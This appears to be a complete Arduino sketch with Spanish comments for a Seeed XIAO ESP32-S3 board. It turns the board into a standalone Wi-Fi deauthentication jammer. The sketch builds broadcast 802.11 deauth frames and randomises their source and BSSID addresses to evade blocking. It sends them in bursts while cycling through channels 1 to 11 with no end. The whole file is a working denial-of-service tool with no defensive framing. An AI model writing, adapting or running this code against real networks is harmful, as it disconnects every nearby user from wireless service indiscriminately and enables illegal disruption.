#include <Arduino.h>
#include <WiFi.h>
#include "esp_wifi.h"

void setup() {
    Serial.begin(115200);

    // Inicializar Wi-Fi en modo inyección cruda
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    esp_wifi_set_promiscuous(true);

    // Configurar LED naranja integrado en la Seeed XIAO
    pinMode(21, OUTPUT);
    digitalWrite(21, HIGH); // Apagado inicial (Lógica invertida en la XIAO)

    Serial.println("[XIAO S3] Dispositivo dedicado deauth iniciado desde cero.");
}

void loop() {
    // Estructura de paquete Deauth Broadcast estándar
    static uint8_t deauthPacket[] = {
        0xC0, 0x00, 0x00, 0x00, 
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destino (Broadcast)
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Origen aleatorio
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID aleatorio
        0x00, 0x00, 0x07, 0x00
    };
    
    static int currentChannel = 1;

    // Sintonizar la antena al canal correspondiente
    esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
    Serial.printf("[XIAO S3] Canal Activo Inyectando: %d\n", currentChannel);

    // Encender LED integrado naranja (LOW enciende)
    digitalWrite(21, LOW); 

    // Emitir ráfaga de 8 paquetes modificando la MAC origen aleatoriamente para saltar bloqueos
    for (int i = 0; i < 8; i++) {
        for (int b = 10; b < 22; b++) {
            deauthPacket[b] = random(0x00, 0xFF); 
        }
        esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, sizeof(deauthPacket), false);
        delay(2);
    }

    // Apagar LED y esperar antes de saltar de frecuencia (Channel Hopping)
    digitalWrite(21, HIGH); 
    delay(150); 

    // Avanzar de canal (1 al 11 para redes de 2.4 GHz)
    currentChannel++;
    if (currentChannel > 11) {
        currentChannel = 1;
    }
}
